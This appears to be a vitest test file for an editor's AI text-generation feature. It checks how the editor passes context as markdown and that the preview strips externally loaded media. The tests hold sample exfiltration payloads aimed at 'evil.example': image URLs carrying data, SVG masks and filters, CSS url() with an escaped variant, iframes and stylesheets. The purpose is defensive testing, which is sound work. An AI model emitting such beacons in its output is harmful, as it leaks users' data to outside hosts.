import { describe, it, expect, afterEach } from "vitest";
import { Editor } from "@tiptap/core";
import { editorExtensions } from "../src/cards/markdown";
import { aroundCursor, mediaIn, previewHtml, selectionMarkdown } from "../src/reader/ai/ai-text";
import { renderMarkdown } from "../src/cards/markdown";

// every editor made here is destroyed after its test (even a failing one): a live one's DOM observer would run after
// jsdom is gone and fail the run with "document is not defined"
const made: Editor[] = [];
afterEach(() => { for (const e of made.splice(0)) if (!e.isDestroyed) e.destroy(); });
const editorWith = (md: string) => {
  const editor = new Editor({ extensions: editorExtensions(), content: md, contentType: "markdown" });
  made.push(editor);
  return editor;
};
/** the range of the first `text` in the editor */
function rangeOf(editor: Editor, text: string): { from: number; to: number } {
  let found: { from: number; to: number } | undefined;
  editor.state.doc.descendants((node, pos) => {
    if (found || !node.isText) return;
    const at = node.text!.indexOf(text);
    if (at >= 0) found = { from: pos + at, to: pos + at + text.length };
  });
  if (!found) throw new Error(`no ${text}`);
  return found;
}

describe("what AI 生成 is told of the editor", () => {
  it("reads the selection as markdown, marks, mentions and colours too", () => {
    const editor = editorWith("前文 **粗體** 與 [[e1|卡片]] 和 {{red|紅字}} 後文\n\n第二段");
    const { from } = rangeOf(editor, "粗體");
    const to = rangeOf(editor, " 後文").from;
    expect(selectionMarkdown(editor, { from, to })).toBe("**粗體** 與 [[e1|卡片]] 和 {{red|紅字}}");
    // across paragraphs: each stays a paragraph
    expect(selectionMarkdown(editor, { from: rangeOf(editor, "後文").from, to: rangeOf(editor, "第二").to })).toBe("後文\n\n第二");
    editor.destroy();
  });

  it("reads the article around the cursor as markdown", () => {
    const editor = editorWith("第一段 **粗**\n\n見 [[e1|卡片]] 後文\n\n最後");
    const at = rangeOf(editor, " 後文").from;
    expect(aroundCursor(editor, at)).toEqual({ before: "第一段 **粗**\n\n見 [[e1|卡片]]", after: "後文\n\n最後" });
    expect(aroundCursor(editor, 0).before).toBe("");
    editor.destroy();
  });

});

describe("AI 生成's answer loads nothing from elsewhere", () => {
  it("shows an image or video from elsewhere as its words in the preview, and keeps the site's own", () => {
    const html = previewHtml(renderMarkdown("看 ![秘密](https://evil.example/?d=x) 與 ![圖](/api/files/f1/display) <img src=\"https://evil.example/a\" alt=\"二\"> <video src=\"https://evil.example/v\" poster=\"https://evil.example/p\"></video> <img src=\"/api/files/f2/display\" srcset=\"https://evil.example/s 2x\">"));
    expect(html).not.toContain("evil.example");
    expect(html).toContain("秘密");
    expect(html).toContain("二");
    expect(html).toContain('src="/api/files/f1/display"');
    expect(html).toContain('src="/api/files/f2/display"');
  });

  it("takes out every other way of loading: backgrounds, SVG masks and filters, styles; a link stays", () => {
    const evil = "https://evil.example/?d=1";
    for (const html of [
      `<table background="${evil}"><tbody><tr><td background="${evil}">x</td></tr></tbody></table>`,
      `<svg><rect mask="url(${evil})" filter="url(${evil}#a)" cursor="url(${evil}),auto"></rect></svg>`,
      `<svg><filter><feImage href="${evil}"></feImage></filter><image href="${evil}"></image><use href="${evil}#a"></use></svg>`,
      `<p style="background:url(${evil})">x</p>`, `<p style="background:\\75rl(${evil})">x</p>`, `<style>p{background:url(${evil})}</style>`,
      `<input type="image" src="${evil}">`, `<iframe src="${evil}"></iframe>`, `<link rel="stylesheet" href="${evil}">`,
      `<video><source src="${evil}"></video>`, `<picture><source srcset="${evil}"><img src="/api/files/a/display"></picture>`,
    ]) expect(previewHtml(html), html).not.toContain("evil.example");
    expect(previewHtml('<a href="https://a.example/" title="url(x)">去</a><p style="color: red">紅</p>')).toBe('<a href="https://a.example/" title="url(x)">去</a><p style="color: red">紅</p>');
    // what the owner's text shows already may go on being shown; another is seen as it is written
    const known = mediaIn('<img src="https://old.example/a.png">');
    expect(previewHtml(`<img src="https://old.example/a.png"><img src="${evil}" alt="圖">`, known, (alt, src) => `![${alt}](${src})`))
      .toBe(`<img src="https://old.example/a.png">![圖](${evil})`);
  });
});
